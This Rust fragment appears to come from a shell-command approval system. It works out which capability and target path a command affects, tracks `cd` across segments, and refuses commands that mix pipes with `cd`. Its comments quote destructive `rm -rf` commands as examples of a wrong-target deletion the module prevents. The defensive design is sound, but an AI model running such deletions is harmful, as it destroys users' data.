    // the `cd` never reaches the `rm` and the delete happens in the ORIGINAL cwd. Measured on this Mac:
    // `cd /tmp/semtest/other | rm -rf build` deleted the cwd's `build` and left `other/build` untouched —
    // while the walk below, carrying `here` across the pipe, would name `other/build`. That is a WRONG
    // TARGET, the single failure this module exists to prevent, and `||` has the identical shape.
    //
    // Rather than model which segments share a shell, refuse the combination
    // outright: a command with a top-level `|` AND a `cd` segment resolves to
    // nothing. The cost is an extra card for pipelines that also change
    // directory; the alternative is an approval spent on a path nobody saw.
    if top_level_cut_indices(cmd)
        .iter()
        .any(|&c| cmd.as_bytes()[c] == b'|')
        && segments.iter().any(|s| starts_a_cd(s))
    {
        return None;
    }

    // The cwd MOVES as we walk: `cd D && rm -rf X` deletes `D/X`, not `cwd/X`.
    // Tracking it is what makes a relative target sound; ignoring a `cd` would
    // anchor the target at the wrong directory, which is the different-target
    // hazard wearing a disguise. A `cd` whose destination we cannot pin to a
    // literal absolute path is not tracked and not skipped — it falls through to
    // `segment_identity`, which knows no `cd` verb and refuses the command.
    let mut here = cwd.to_path_buf();
    let mut resolved: Option<(Capability, PathBuf)> = None;
    for seg in &segments {
        let seg = seg.trim();
        if seg.is_empty() {
            continue;
        }
        if let Some(dest) = cd_destination(seg, &here, home) {
            here = dest;
            continue;
        }
        // A segment whose entire effect is bytes on stdout touches no resource, so it cannot be part of the
        // decision. `echo done` after a delete is the commonest rewording corpus.
        if is_inert_segment(seg) {
            continue;
        }
        let this = segment_identity(seg, &here, home)?;
        match &resolved {
            None => resolved = Some(this),
            Some(prev) if *prev == this => {}
            // Two different capabilities or two different targets in one command:
            // it is not ONE decision, so it gets its own card.
            Some(_) => return None,
        }
    }
    let (cap, target) = resolved?;
    Some(format!("{}:{}", cap.as_str(), target.display()))
}

